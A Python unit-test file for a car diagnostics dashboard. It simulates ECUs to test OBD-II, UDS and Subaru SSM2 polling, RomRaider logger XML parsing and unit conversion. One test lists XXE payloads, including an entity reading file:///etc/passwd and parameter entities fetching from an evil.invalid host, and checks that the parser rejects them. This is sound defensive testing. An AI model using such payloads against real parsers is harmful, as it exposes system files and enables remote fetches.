"""Deterministic simulator and loopback tests for Step 0B-2 protocols and units.

Covers:
- SAE J1979 OBD-II (Mode 01 discovery & batched polling, Mode 03/07/04 DTC, Mode 09 VIN/CALID/CVN)
- ISO 14229-1 UDS (0x10/0x3E/0x22/0x2C DDDI/0x23/0x19/0x14, NRC 0x78 Response Pending)
- RomRaider logger_*.xml parser (P*/E*/S*/DTCs/multi-unit conversions + XXE defense)
- Subaru SSM2 over CAN (ISO-TP) and K-Line (4800 baud with echo stripping)
- Metric/Imperial global & per-channel unit switching across ChannelCatalog, metric_value,
  series_window, sparkline_windows, range_stats, and RomLiveTracker logparam/unit alignment
"""

from __future__ import annotations

import struct
import tempfile
import unittest
from pathlib import Path

from nulz import settings as dashboard_settings
from nulz import units as dashboard_units
from nulz.controller import DashboardController
from nulz.protocols import (
    SSM_CMD_CAN_ECU_INIT,
    SSM_CMD_ECU_INIT,
    SSM_RESP_CAN_ECU_INIT,
    SSM_RESP_ECU_INIT,
    LoggerParamDef,
    LoggerSwitchDef,
    LoggerXmlDefinition,
    Obd2Session,
    ProtocolError,
    RomRaiderLoggerXmlProvider,
    SsmProtocol,
    UdsDidSpec,
    UdsProtocol,
    default_protocol_registry,
    parse_ssm_init_payload,
)
from nulz.rom.defs import (
    AxisDef,
    RomDefinition,
    RomIdDef,
    ScalingDef,
    TableDef,
)
from nulz.rom.engine import RomSession
from nulz.rom.tracker import RomLiveTracker
from nulz.transport.base import (
    TransportConfig,
)
from nulz.transport.serial_kline import SerialKlineTransport
from tests._protocols_helpers import (
    SAMPLE_LOGGER_XML,
    _FakeKlineSsmSerial,
    _IsoTpLoopbackEcuConnection,
)

__all__ = ["SAMPLE_LOGGER_XML", "_FakeKlineSsmSerial", "_IsoTpLoopbackEcuConnection"]


class Obd2ProtocolTests(unittest.TestCase):
    def test_obd2_discovery_polling_fallback_dtc_and_mode09(self) -> None:
        reject_multi = [False]
        cleared = [False]
        pending_once = [True]

        # Supported PIDs bitmap for 0x00:
        # 0x05 (ECT), 0x0C (RPM), 0x0D (VSS), 0x0E (Timing), 0x10 (MAF), 0x20 (next page)
        mask_00 = (
            (1 << (32 - 5))
            | (1 << (32 - 12))
            | (1 << (32 - 13))
            | (1 << (32 - 14))
            | (1 << (32 - 16))
            | (1 << 0)
        )
        # Page 0x20: 0x33 (Baro = 0x20 + 0x13 -> bit 19), no 0x40 continuation
        mask_20 = 1 << (32 - (0x33 - 0x20))

        pid_values = {
            0x05: bytes([125]),  # 85 degC
            0x0C: struct.pack(">H", 3200 * 4),  # 3200 RPM
            0x0D: bytes([100]),  # 100 km/h
            0x0E: bytes([168]),  # 20.0 degBTDC
            0x10: struct.pack(">H", 1234),  # 12.34 g/s
            0x33: bytes([101]),  # 101 kPa
        }

        def ecu_handler(req: bytes) -> bytes | list[bytes]:
            mode = req[0]
            result: bytes | list[bytes] = b"\x7f" + bytes([mode, 0x11])
            if mode == 0x01:
                pids = list(req[1:])
                if len(pids) > 1 and reject_multi[0]:
                    result = b"\x7f\x01\x13"
                else:
                    resp = bytearray([0x41])
                    for pid in pids:
                        if pid == 0x00:
                            resp.append(0x00)
                            resp.extend(struct.pack(">I", mask_00))
                        elif pid == 0x20:
                            resp.append(0x20)
                            resp.extend(struct.pack(">I", mask_20))
                        elif pid in pid_values:
                            resp.append(pid)
                            resp.extend(pid_values[pid])
                    if pending_once[0] and pids == [0x0C]:
                        pending_once[0] = False
                        result = [b"\x7f\x01\x78", bytes(resp)]
                    else:
                        result = bytes(resp)
            elif mode == 0x03:
                # 2 confirmed DTCs: P0300 (0x0300) and U1000 (0xD000) + trailing 0x0000
                result = b"\x43\x02\x03\x00\xd0\x00\x00\x00"
            elif mode == 0x07:
                # 1 pending DTC: P0171 (0x0171)
                result = b"\x47\x01\x01\x71"
            elif mode == 0x04:
                cleared[0] = True
                result = b"\x44"
            elif mode == 0x09 and len(req) >= 2:
                mode09_replies = {
                    0x02: b"\x49\x02\x01" + b"JN1CV61E08M123456",
                    0x04: b"\x49\x04\x01" + b"CAL01A".ljust(16, b"\x00"),
                    0x06: b"\x49\x06\x01\x12\x34\xab\xcd",
                }
                result = mode09_replies.get(req[1], result)
            return result

        conn = _IsoTpLoopbackEcuConnection(ecu_handler)
        reg = default_protocol_registry()
        session = reg.create_session("obd2", conn)
        assert isinstance(session, Obd2Session)
        with session:
            params = session.discover_parameters()
            keys = {p.key for p in params}
            self.assertEqual(
                keys,
                {"obd:ect", "obd:rpm", "obd:vss", "obd:timing", "obd:maf", "obd:baro"},
            )
            # NRC 0x78 Response Pending on single read_pid(0x0C) resolves transparently.
            self.assertAlmostEqual(session.read_pid(0x0C), 3200.0, places=2)

            # Batched multi-PID polling in a single ISO-TP round-trip.
            session.select_parameters(["P8", "obd:ect", "obd:vss", "obd:maf"])
            before_tx = len(conn.tx_payloads)
            sample = session.poll_once()
            self.assertEqual(len(conn.tx_payloads) - before_tx, 1)
            self.assertAlmostEqual(sample.values["obd:rpm"], 3200.0, places=2)
            self.assertAlmostEqual(sample.values["obd:ect"], 85.0, places=2)
            self.assertAlmostEqual(sample.values["obd:vss"], 100.0, places=2)
            self.assertAlmostEqual(sample.values["obd:maf"], 12.34, places=2)
            self.assertAlmostEqual(sample.logparam_values["P8"], 3200.0, places=2)

            # Automatic degradation to single-PID polling when ECU rejects multi-PID frame.
            reject_multi[0] = True
            sample_fb = session.poll_once()
            self.assertFalse(session.multi_pid)
            self.assertAlmostEqual(sample_fb.values["obd:rpm"], 3200.0, places=2)
            self.assertAlmostEqual(sample_fb.values["obd:ect"], 85.0, places=2)

            # DTC read (Mode 03 + Mode 07) and clear (Mode 04).
            dtcs = session.read_dtcs(include_pending=True)
            self.assertEqual(
                [(d.code, d.status) for d in dtcs],
                [
                    ("P0300", "confirmed"),
                    ("U1000", "confirmed"),
                    ("P0171", "pending"),
                ],
            )
            self.assertTrue(session.clear_dtcs())
            self.assertTrue(cleared[0])

            # Mode 09 multi-frame ISO-TP VIN, CALID, CVN.
            info = session.read_ecu_info()
            self.assertEqual(info.vin, "JN1CV61E08M123456")
            self.assertEqual(info.cal_id, "CAL01A")
            self.assertEqual(info.cvn, "1234ABCD")


class UdsProtocolTests(unittest.TestCase):
    def test_uds_session_nrc78_dddi_memory_and_dtc(self) -> None:
        dddi_map: dict[int, list[int]] = {}
        did_store: dict[int, bytes] = {
            0xF190: b"JN1CV61E08M999999",
            0x1001: struct.pack(">H", 2400),
            0x1002: bytes([130]),
        }
        mem_store = {0xFFFF1000: bytes([0xAA, 0xBB, 0xCC, 0xDD])}
        tester_presents = [0]
        dtc_cleared = [False]
        nrc78_once = [True]

        def ecu_handler(req: bytes) -> bytes | list[bytes]:
            sid = req[0]
            result: bytes | list[bytes] = bytes([0x7F, sid, 0x11])
            if sid == 0x10:
                result = bytes([0x50, req[1], 0x00, 0x32, 0x01, 0xF4])
            elif sid == 0x3E:
                tester_presents[0] += 1
                result = bytes([0x7E, req[1] & 0x7F])
            elif sid == 0x2C:
                sub = req[1]
                dddi = struct.unpack(">H", req[2:4])[0]
                if sub == 0x03:
                    dddi_map.pop(dddi, None)
                    result = bytes([0x6C, 0x03]) + req[2:4]
                elif sub == 0x01:
                    src_dids: list[int] = []
                    pos = 4
                    while pos + 4 <= len(req):
                        src_dids.append(struct.unpack(">H", req[pos : pos + 2])[0])
                        pos += 4
                    dddi_map[dddi] = src_dids
                    result = bytes([0x6C, 0x01]) + req[2:4]
                else:
                    result = b"\x7f\x2c\x12"
            elif sid == 0x22:
                if nrc78_once[0]:
                    nrc78_once[0] = False
                    result = [
                        b"\x7f\x22\x78",
                        b"\x62" + req[1:3] + did_store[struct.unpack(">H", req[1:3])[0]],
                    ]
                else:
                    resp = bytearray([0x62])
                    pos = 1
                    missing = False
                    while pos + 2 <= len(req):
                        did = struct.unpack(">H", req[pos : pos + 2])[0]
                        pos += 2
                        if did in dddi_map:
                            resp.extend(struct.pack(">H", did))
                            for src_did in dddi_map[did]:
                                resp.extend(did_store[src_did])
                        elif did in did_store:
                            resp.extend(struct.pack(">H", did))
                            resp.extend(did_store[did])
                        else:
                            missing = True
                            break
                    result = b"\x7f\x22\x31" if missing else bytes(resp)
            elif sid == 0x23:
                alfid = req[1]
                addr_len = alfid & 0x0F
                size_len = (alfid >> 4) & 0x0F
                addr = int.from_bytes(req[2 : 2 + addr_len], "big")
                size = int.from_bytes(req[2 + addr_len : 2 + addr_len + size_len], "big")
                result = b"\x63" + mem_store[addr][:size]
            elif sid == 0x19 and req[1] == 0x02:
                # 0x59 0x02 <avail_mask> <3B DTC + status>...
                # P0300-00 (confirmed 0x08), P0171-12 (pending 0x04)
                result = b"\x59\x02\xff\x03\x00\x00\x08\x01\x71\x12\x04"
            elif sid == 0x14:
                dtc_cleared[0] = True
                result = b"\x54"
            return result

        now_t = [10.0]
        conn = _IsoTpLoopbackEcuConnection(ecu_handler)
        dids = (
            UdsDidSpec("rpm", "RPM", "Engine", "RPM", 0, did=0x1001, length=2, scale=1.0),
            UdsDidSpec(
                "ect", "Coolant", "Temps", "degC", 1, did=0x1002, length=1, scale=1.0, offset=-40.0
            ),
        )
        session = UdsProtocol().create_session(conn, dids=dids, tester_present_interval_s=1.0)
        session._clock = lambda: now_t[0]
        with session:
            session.start_diagnostic_session(0x03)
            # First read hits NRC 0x78 Response Pending then resolves cleanly.
            info = session.read_ecu_info()
            self.assertEqual(info.vin, "JN1CV61E08M999999")

            # Fast-poll via 0x2C DDDI: defines 0xF200 once and polls both DIDs in 1 round-trip.
            session.select_parameters(["uds:rpm", "uds:ect"])
            s1 = session.poll_once()
            self.assertAlmostEqual(s1.values["uds:rpm"], 2400.0, places=2)
            self.assertAlmostEqual(s1.values["uds:ect"], 90.0, places=2)
            # Second poll reuses DDDI without redefining 0x2C and triggers TesterPresent.
            now_t[0] += 1.5
            before_tx = len(conn.tx_payloads)
            s2 = session.poll_once()
            self.assertEqual(tester_presents[0], 1)
            new_sids = [p[0] for p in conn.tx_payloads[before_tx:]]
            self.assertEqual(new_sids, [0x3E, 0x22])
            self.assertAlmostEqual(s2.values["uds:rpm"], 2400.0, places=2)

            # ReadMemoryByAddress (0x23).
            self.assertEqual(session.read_memory_by_address(0xFFFF1000, 4), b"\xaa\xbb\xcc\xdd")

            # UDS DTC read (0x19 0x02) & clear (0x14).
            dtcs = session.read_dtcs()
            self.assertEqual(
                [(d.code, d.status) for d in dtcs],
                [
                    ("P0300", "confirmed"),
                    ("P0171-12", "pending"),
                ],
            )
            self.assertTrue(session.clear_dtcs())
            self.assertTrue(dtc_cleared[0])


class SsmAndLoggerXmlTests(unittest.TestCase):
    def _make_ssm_ecu_handler(
        self,
        ram_map: dict[int, int],
        *,
        transport_mode: str = "kline",
        cap_bytes: bytes = bytes([0xF0]),
        ssm_id_bytes: bytes = b"\x12\x34\x56",
        ecu_id_hex: str = "4B12784007",
    ):
        init_body = ssm_id_bytes + bytes.fromhex(ecu_id_hex) + cap_bytes

        def handler(req: bytes) -> bytes:
            cmd = req[0]
            if cmd == SSM_CMD_ECU_INIT:
                # Real Subaru Denso CAN ECUs reject K-Line 0xBF with NRC 0x11.
                return (
                    b"\x7f\xbf\x11"
                    if transport_mode == "can"
                    else bytes([SSM_RESP_ECU_INIT]) + init_body
                )
            if cmd == SSM_CMD_CAN_ECU_INIT:
                return (
                    bytes([SSM_RESP_CAN_ECU_INIT]) + init_body
                    if transport_mode == "can"
                    else b"\x7f\xaa\x11"
                )
            if cmd == 0xA8:
                out = bytearray([0xE8])
                pos = 2
                while pos + 3 <= len(req):
                    addr = int.from_bytes(req[pos : pos + 3], "big")
                    pos += 3
                    out.append(ram_map.get(addr, 0))
                return bytes(out)
            if cmd == 0xA0:
                addr = int.from_bytes(req[2:5], "big")
                length = req[5] + 1
                return bytes([0xE0]) + bytes(ram_map.get(addr + i, 0) for i in range(length))
            if cmd == 0xB8:
                addr = int.from_bytes(req[1:4], "big")
                val = req[4]
                ram_map[addr] = val
                return bytes([0xF8, val])
            raise AssertionError(f"unexpected SSM cmd 0x{cmd:02X}")

        return handler

    def test_logger_xml_xxe_rejected_and_ssm_kline_and_can_polling(self) -> None:
        provider = RomRaiderLoggerXmlProvider()
        # XXE / ENTITY declarations must be rejected cleanly.
        with self.assertRaises(ValueError):
            provider.load_bytes(b'<!DOCTYPE foo [<!ENTITY xxe "bad">]><logger/>')

        defn = provider.load_bytes(SAMPLE_LOGGER_XML)
        self.assertEqual(defn.protocol_id, "SSM")
        self.assertEqual(len(defn.parameters), 4)
        self.assertEqual(len(defn.ecu_params), 2)
        self.assertEqual(len(defn.switches), 1)
        self.assertEqual(len(defn.dtcodes), 2)

        fbkc_bytes = struct.pack(">f", -1.40)
        ram_map = {
            0x000008: 128,  # ECT = 88.0 degC
            0x00000E: 0x3E,  # RPM = 0x3E80 / 4 = 4000 RPM
            0x00000F: 0x80,
            0x000010: 120,  # VSS = 120.0 km/h
            0x000061: 0x80,  # S10 bit7 = 1
            0xFF6B80: fbkc_bytes[0],
            0xFF6B81: fbkc_bytes[1],
            0xFF6B82: fbkc_bytes[2],
            0xFF6B83: fbkc_bytes[3],
            0x000090: 0x80,  # D1 P0011 stored (memaddr bit 7)
            0x00008E: 0x40,  # D2 P0300 pending (tmpaddr bit 6)
        }
        kline_handler = self._make_ssm_ecu_handler(ram_map, transport_mode="kline")
        can_handler = self._make_ssm_ecu_handler(ram_map, transport_mode="can")

        # 1. SSM2 over K-Line (4800 baud with echo stripping, 0xBF -> 0xFF).
        kline_ser = _FakeKlineSsmSerial(kline_handler)
        kline_prov = SerialKlineTransport(serial_factory=lambda *_a, **_kw: kline_ser)
        with kline_prov.open(
            TransportConfig(provider_id="serial-kline", interface="ssm", channel="COM4")
        ) as kconn:
            ssm_k = SsmProtocol().create_session(kconn, logger_def=defn)
            self.assertEqual(ssm_k.transport_mode, "kline")
            with ssm_k:
                params = ssm_k.discover_parameters()
                pkeys = {p.key for p in params}
                # Capability byte filters out P99; ECU ID 4B12784007 includes E2 and excludes E99.
                self.assertEqual(pkeys, {"ssm:P2", "ssm:P8", "ssm:P9", "ssm:E2", "ssm:S10"})
                ssm_k.select_parameters(["P2", "P8", "P9", "E2", "S10"])
                sample = ssm_k.poll_once()
                self.assertAlmostEqual(sample.values["ssm:P2"], 88.0, places=2)
                self.assertAlmostEqual(sample.values["ssm:P8"], 4000.0, places=2)
                self.assertAlmostEqual(sample.values["ssm:P9"], 120.0, places=2)
                self.assertAlmostEqual(sample.values["ssm:E2"], -1.40, places=2)
                self.assertEqual(sample.values["ssm:S10"], 1.0)
                self.assertAlmostEqual(sample.logparam_values["P8"], 4000.0, places=2)
                self.assertAlmostEqual(sample.logparam_values["E2"], -1.40, places=2)
                # Block read & DTC read & clear DTC.
                self.assertEqual(ssm_k.read_block(0x00000E, 2), b"\x3e\x80")
                dtcs = ssm_k.read_dtcs()
                self.assertEqual(
                    [(d.code, d.status) for d in dtcs],
                    [
                        ("P0011", "confirmed"),
                        ("P0300", "pending"),
                    ],
                )
                self.assertTrue(ssm_k.clear_dtcs())
                self.assertEqual(ram_map[0x000060], 0x40)

        # 2. SSM2 over CAN (ISO-TP 0x7E0/0x7E8, 0xAA -> 0xEA).
        can_conn = _IsoTpLoopbackEcuConnection(can_handler)
        ssm_can = SsmProtocol().create_session(can_conn, logger_def=defn, transport_mode="can")
        with ssm_can:
            info = ssm_can.read_ecu_info()
            self.assertEqual(can_conn.tx_payloads[0], bytes([SSM_CMD_CAN_ECU_INIT]))
            self.assertEqual(info.ecu_id, "4B12784007")
            self.assertEqual(info.extra.get("ssm_id"), "123456")
            self.assertEqual(
                {p.key for p in ssm_can.available_parameters()},
                {"ssm:P2", "ssm:P8", "ssm:P9", "ssm:E2", "ssm:S10"},
            )
            ssm_can.select_parameters(["P8", "E2"])
            sample_can = ssm_can.poll_once()
            self.assertAlmostEqual(sample_can.values["ssm:P8"], 4000.0, places=2)
            self.assertAlmostEqual(sample_can.values["ssm:E2"], -1.40, places=2)

    def test_ssm_can_init_0xaa_0xea_fallback_and_strict_validation(self) -> None:
        init_body = bytes.fromhex("A21008") + bytes.fromhex("5204144007") + bytes([0xF3, 0xFA])

        # parse_ssm_init_payload accepts 0xEA and 0xFF by default and enforces expected_response.
        can_info = parse_ssm_init_payload(bytes([SSM_RESP_CAN_ECU_INIT]) + init_body)
        self.assertEqual(can_info.ssm_id, "A21008")
        self.assertEqual(can_info.ecu_id, "5204144007")
        self.assertEqual(can_info.capability_bytes, bytes([0xF3, 0xFA]))

        kline_info = parse_ssm_init_payload(bytes([SSM_RESP_ECU_INIT]) + init_body)
        self.assertEqual(kline_info.ecu_id, "5204144007")

        with self.assertRaises(ProtocolError):
            parse_ssm_init_payload(
                bytes([SSM_RESP_ECU_INIT]) + init_body,
                expected_response=SSM_RESP_CAN_ECU_INIT,
            )
        with self.assertRaises(ProtocolError):
            parse_ssm_init_payload(
                bytes([SSM_RESP_CAN_ECU_INIT]) + init_body,
                expected_response=SSM_RESP_ECU_INIT,
            )
        with self.assertRaises(ProtocolError):
            parse_ssm_init_payload(b"\xea\xa2\x10")

        # CAN gateway that rejects 0xAA with NRC 0x11 and answers 0xBF -> 0xFF falls back cleanly.
        def fallback_ecu(req: bytes) -> bytes:
            if req[0] == SSM_CMD_CAN_ECU_INIT:
                return b"\x7f\xaa\x11"
            if req[0] == SSM_CMD_ECU_INIT:
                return bytes([SSM_RESP_ECU_INIT]) + init_body
            return b"\x7f" + bytes([req[0], 0x11])

        fb_conn = _IsoTpLoopbackEcuConnection(fallback_ecu)
        with SsmProtocol().create_session(fb_conn, transport_mode="can") as ssm_fb:
            fb_info = ssm_fb.ecu_init()
            self.assertEqual(
                fb_conn.tx_payloads,
                [bytes([SSM_CMD_CAN_ECU_INIT]), bytes([SSM_CMD_ECU_INIT])],
            )
            self.assertEqual(fb_info.ecu_id, "5204144007")
            self.assertEqual(fb_info.ssm_id, "A21008")

        # Non-unsupported NRC (0x21 busyRepeatRequest) does not trigger 0xBF fallback.
        busy_conn = _IsoTpLoopbackEcuConnection(lambda _req: b"\x7f\xaa\x21")
        with SsmProtocol().create_session(busy_conn, transport_mode="can") as ssm_busy:
            with self.assertRaises(ProtocolError):
                ssm_busy.ecu_init()
            self.assertEqual(busy_conn.tx_payloads, [bytes([SSM_CMD_CAN_ECU_INIT])])

        # Both 0xAA and 0xBF rejected -> raises ProtocolError.
        reject_conn = _IsoTpLoopbackEcuConnection(lambda req: bytes([0x7F, req[0], 0x11]))
        with SsmProtocol().create_session(reject_conn, transport_mode="can") as ssm_rej:
            with self.assertRaises(ProtocolError):
                ssm_rej.ecu_init()
            self.assertEqual(
                reject_conn.tx_payloads,
                [bytes([SSM_CMD_CAN_ECU_INIT]), bytes([SSM_CMD_ECU_INIT])],
            )

        # K-Line must send 0xBF and reject 0xEA responses.
        kline_sent: list[bytes] = []

        def bad_kline(req: bytes) -> bytes:
            kline_sent.append(req)
            return bytes([SSM_RESP_CAN_ECU_INIT]) + init_body

        kline_ser = _FakeKlineSsmSerial(bad_kline)
        kline_prov = SerialKlineTransport(serial_factory=lambda *_a, **_kw: kline_ser)
        with (
            kline_prov.open(
                TransportConfig(provider_id="serial-kline", interface="ssm", channel="COM4")
            ) as kconn,
            SsmProtocol().create_session(kconn, transport_mode="kline") as ssm_k,
        ):
            with self.assertRaises(ProtocolError):
                ssm_k.ecu_init()
            self.assertEqual(kline_sent, [bytes([SSM_CMD_ECU_INIT])])

    def test_romraider_bom_doctype_xxe_switch_capability_and_gauge_units(self) -> None:
        provider = RomRaiderLoggerXmlProvider()

        # Official RomRaider header: UTF-8 BOM + <!DOCTYPE logger SYSTEM "logger.dtd"[]>.
        official_xml = (
            b'\xef\xbb\xbf<?xml version="1.0" encoding="UTF-8"?>\r\n'
            b'<!DOCTYPE logger SYSTEM "logger.dtd"[]>\r\n'
            b'<logger version="370">\r\n'
            b"  <protocols>\r\n"
            b'    <protocol id="SSM">\r\n'
            b"      <parameters>\r\n"
            b'        <parameter id="P2" name="Coolant Temperature" desc="ECT &amp; Temp" '
            b'ecubyteindex="8" ecubit="6" target="1">\r\n'
            b"          <address>0x000008</address>\r\n"
            b"          <conversions>\r\n"
            b'            <conversion units="Degrees C" expr="x-40" format="0" />\r\n'
            b'            <conversion units="Degrees F" expr="32+9*(x-40)/5" format="0" />\r\n'
            b"          </conversions>\r\n"
            b"        </parameter>\r\n"
            b'        <parameter id="P7" name="Manifold Absolute Pressure" '
            b'ecubyteindex="8" ecubit="1" target="1">\r\n'
            b"          <address>0x00000D</address>\r\n"
            b"          <conversions>\r\n"
            b'            <conversion units="kPa" expr="x" format="0" />\r\n'
            b'            <conversion units="bar" expr="x/100" format="0.000" />\r\n'
            b'            <conversion units="psi" expr="x*37/255" format="0.00" />\r\n'
            b"          </conversions>\r\n"
            b"        </parameter>\r\n"
            b'        <parameter id="P24" name="Atmospheric Pressure" '
            b'ecubyteindex="8" ecubit="0" target="1">\r\n'
            b"          <address>0x000023</address>\r\n"
            b"          <conversions>\r\n"
            b'            <conversion units="kPa" expr="x" format="0" />\r\n'
            b'            <conversion units="bar" expr="x/100" format="0.000" />\r\n'
            b'            <conversion units="psi" expr="x*37/255" format="0.00" />\r\n'
            b"          </conversions>\r\n"
            b"        </parameter>\r\n"
            b'        <parameter id="P25" name="Manifold Relative Pressure" '
            b'ecubyteindex="9" ecubit="7" target="1">\r\n'
            b"          <address>0x000024</address>\r\n"
            b"          <conversions>\r\n"
            b'            <conversion units="kPa" expr="x-128" format="0" />\r\n'
            b'            <conversion units="bar" expr="(x-128)/100" format="0.000" />\r\n'
            b'            <conversion units="psi" expr="(x-128)*37/255" format="0.00" />\r\n'
            b'            <conversion units="hPa" expr="(x-128)*10" format="0" />\r\n'
            b"          </conversions>\r\n"
            b"        </parameter>\r\n"
            b"      </parameters>\r\n"
            b"      <switches>\r\n"
            b'        <switch id="S1" name="AT Vehicle ID" byte="0x000061" bit="6" '
            b'ecubyteindex="10" target="1" />\r\n'
            b'        <switch id="S2" name="Bit Zero Switch" byte="0x000061" bit="0" '
            b'ecubyteindex="10" target="1" />\r\n'
            b'        <switch id="S99" name="DPF Glow Relay" byte="0x000070" bit="5" '
            b'ecubyteindex="10" target="1" />\r\n'
            b'        <switch id="S100" name="Out Of Range Cap" byte="0x000071" bit="3" '
            b'ecubyteindex="40" target="1" />\r\n'
            b'        <switch id="S10" name="Explicit EcuBit" byte="0x000061" bit="7" '
            b'ecubyteindex="10" ecubit="4" target="1" />\r\n'
            b'        <switch id="S101" name="Unfiltered Switch" byte="0x000061" bit="2" '
            b'target="1" />\r\n'
            b"      </switches>\r\n"
            b"    </protocol>\r\n"
            b"  </protocols>\r\n"
            b"</logger>\r\n"
        )
        defn = provider.load_bytes(official_xml)
        self.assertEqual(defn.version, "370")

        # Harmless DOCTYPE without [] or with whitespace subset also parses cleanly.
        self.assertEqual(
            provider.load_bytes(
                b'\xef\xbb\xbf<?xml version="1.0"?>'
                b'<!DOCTYPE logger SYSTEM "logger.dtd">'
                b'<logger><protocols><protocol id="SSM"/></protocols></logger>'
            ).protocol_id,
            "SSM",
        )
        self.assertEqual(
            provider.load_bytes(
                b'<!DOCTYPE logger SYSTEM "logger.dtd" [ \n ]>'
                b'<logger><protocols><protocol id="SSM"/></protocols></logger>'
            ).protocol_id,
            "SSM",
        )

        # XXE / entity / parameter-entity / notation / external-ref / non-empty subset rejected.
        malicious_payloads = (
            b'<!DOCTYPE logger [<!ENTITY xxe "bad">]><logger>&xxe;</logger>',
            b'<!DOCTYPE logger [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><logger>&xxe;</logger>',
            b'<!DOCTYPE logger [<!ENTITY % pe SYSTEM "http://evil.invalid/a.dtd"> %pe;]><logger/>',
            b"<!DOCTYPE logger [<!ENTITY % pe \"<!ENTITY x 'y'>\"> %pe;]><logger/>",
            b'<!DOCTYPE logger SYSTEM "logger.dtd" [%pe;]><logger/>',
            b'<!DOCTYPE logger [<!NOTATION n SYSTEM "x">]><logger/>',
            b'<!DOCTYPE logger [<!ENTITY img SYSTEM "http://evil.invalid/a" NDATA gif>]><logger/>',
            b"<!DOCTYPE logger [<!ELEMENT logger EMPTY>]><logger/>",
            b'<!DOCTYPE logger SYSTEM "logger.dtd"[]><logger>&ext;</logger>',
        )
        for bad_xml in malicious_payloads:
            with self.assertRaises(ValueError, msg=f"expected rejection for {bad_xml!r}"):
                provider.load_bytes(bad_xml)

        # Switch capability filtering: omitted ecubit defaults to bit when ecubyteindex is set.
        s1_def = defn.param_by_id("S1")
        s2_def = defn.param_by_id("S2")
        s99_def = defn.param_by_id("S99")
        s10_def = defn.param_by_id("S10")
        s101_def = defn.param_by_id("S101")
        assert isinstance(s1_def, LoggerSwitchDef)
        assert isinstance(s2_def, LoggerSwitchDef)
        assert isinstance(s99_def, LoggerSwitchDef)
        assert isinstance(s10_def, LoggerSwitchDef)
        assert isinstance(s101_def, LoggerSwitchDef)
        self.assertEqual(s1_def.ecu_bit, 6)
        self.assertEqual(s2_def.ecu_bit, 0)
        self.assertEqual(s99_def.ecu_bit, 5)
        self.assertEqual(s10_def.ecu_bit, 4)  # explicit ecubit preserved
        self.assertIsNone(s101_def.ecu_bit)

        # init_bytes: 3B SSM ID + 5B ECU ID + cap[8]=0x43 (P2,P7,P24) + cap[9]=0x80 (P25)
        # + cap[10]=0b0101_0001 (bit6=S1, bit4=S10, bit0=S2; bit5=S99 is 0!).
        init_bytes = bytes(8) + bytes([0x43, 0x80, 0x51])
        resolved = defn.parameters_for_ecu(capability_bytes=init_bytes)
        rkeys = {p.key for p in resolved}
        self.assertEqual(
            rkeys,
            {"ssm:P2", "ssm:P7", "ssm:P24", "ssm:P25", "ssm:S1", "ssm:S2", "ssm:S10", "ssm:S101"},
        )
        self.assertNotIn("ssm:S99", rkeys)
        self.assertNotIn("ssm:S100", rkeys)

        # Direct LoggerSwitchDef construction without ecu_bit also filters via effective_ecu_bit.
        direct_def = LoggerXmlDefinition(
            switches=(
                LoggerSwitchDef(id="S_ON", name="On", address=0x61, bit=6, ecu_byte_index=10),
                LoggerSwitchDef(id="S_OFF", name="Off", address=0x61, bit=5, ecu_byte_index=10),
            )
        )
        direct_params = direct_def.parameters_for_ecu(capability_bytes=init_bytes)
        self.assertEqual([p.key for p in direct_params], ["ssm:S_ON"])
        self.assertEqual(direct_params[0].ecu_bit, 6)

        # Unit aliases: "Degrees C" / "Degrees F" normalize and convert accurately.
        self.assertEqual(dashboard_units.normalize_unit_key("Degrees C"), "degc")
        self.assertEqual(dashboard_units.normalize_unit_key("Degrees F"), "degf")
        self.assertTrue(dashboard_units.is_metric_unit("Degrees C"))
        self.assertTrue(dashboard_units.is_imperial_unit("Degrees F"))
        self.assertAlmostEqual(
            dashboard_units.convert_value(100.0, "Degrees C", "Degrees F"), 212.0, places=3
        )
        self.assertAlmostEqual(
            dashboard_units.convert_value(32.0, "Degrees F", "Degrees C"), 0.0, places=3
        )
        disp_f, conv_f = dashboard_units.resolve_display_unit("Degrees C", unit_system="imperial")
        self.assertEqual(disp_f, "degF")
        assert conv_f is not None
        self.assertAlmostEqual(conv_f.apply(85.0), 185.0, places=3)

        # P25 relative pressure units normalized to gauge without altering P7 / P24.
        p7_def = defn.param_by_id("P7")
        p24_def = defn.param_by_id("P24")
        p25_def = defn.param_by_id("P25")
        p2_def = defn.param_by_id("P2")
        assert isinstance(p7_def, LoggerParamDef) and isinstance(p24_def, LoggerParamDef)
        assert isinstance(p25_def, LoggerParamDef) and isinstance(p2_def, LoggerParamDef)
        self.assertEqual([c.units for c in p7_def.conversions], ["kPa", "bar", "psi"])
        self.assertEqual([c.units for c in p24_def.conversions], ["kPa", "bar", "psi"])
        self.assertEqual(
            [c.units for c in p25_def.conversions], ["kPa(g)", "bar(g)", "psi(g)", "hPa"]
        )
        self.assertEqual(p2_def.select_conversion(unit_system="metric").units, "Degrees C")
        self.assertEqual(p2_def.select_conversion(unit_system="imperial").units, "Degrees F")
        self.assertEqual(p25_def.select_conversion(unit_system="metric").units, "kPa(g)")
        self.assertEqual(p25_def.select_conversion(unit_system="imperial").units, "psi(g)")

        # Gauge conversion on P25 does not subtract atmospheric pressure twice; P7/P24 stay abs.
        self.assertAlmostEqual(dashboard_units.convert_value(0.0, "kPa(g)", "psig"), 0.0, places=4)
        self.assertAlmostEqual(dashboard_units.convert_value(0.0, "bar(g)", "psig"), 0.0, places=4)
        self.assertAlmostEqual(
            dashboard_units.convert_value(100.0, "kPa(g)", "psig"), 14.5038, places=3
        )
        self.assertAlmostEqual(dashboard_units.convert_value(101.325, "kPa", "psig"), 0.0, places=4)
        self.assertAlmostEqual(
            dashboard_units.convert_value(101.325, "kPa", "psi"), 14.6959, places=3
        )

        # End-to-end controller Metric -> Imperial check for P2 (Degrees C), P25 (gauge), P7 (abs).
        with tempfile.TemporaryDirectory() as td:
            ctrl = DashboardController(settings_path=Path(td) / "settings.json")
            try:
                from nulz.protocols import ProtocolSample

                ctrl.load_logger_xml(defn)
                ctrl.ingest_protocol_sample(
                    ProtocolSample(
                        protocol_id="ssm",
                        timestamp=1.0,
                        values={
                            "ssm:P2": 100.0,  # 100 Degrees C -> 212 degF
                            "ssm:P7": 101.325,  # 101.325 kPa abs -> 14.696 psi abs
                            "ssm:P24": 101.325,  # 101.325 kPa abs -> 14.696 psi abs
                            "ssm:P25": 0.0,  # 0.0 kPa(g) -> 0.0 psig (not -14.7!)
                        },
                        logparam_values={
                            "P2": 100.0,
                            "P7": 101.325,
                            "P24": 101.325,
                            "P25": 0.0,
                        },
                    ),
                    now=1.0,
                )
                ctrl.set_unit_system("imperial")
                assert ctrl.catalog is not None
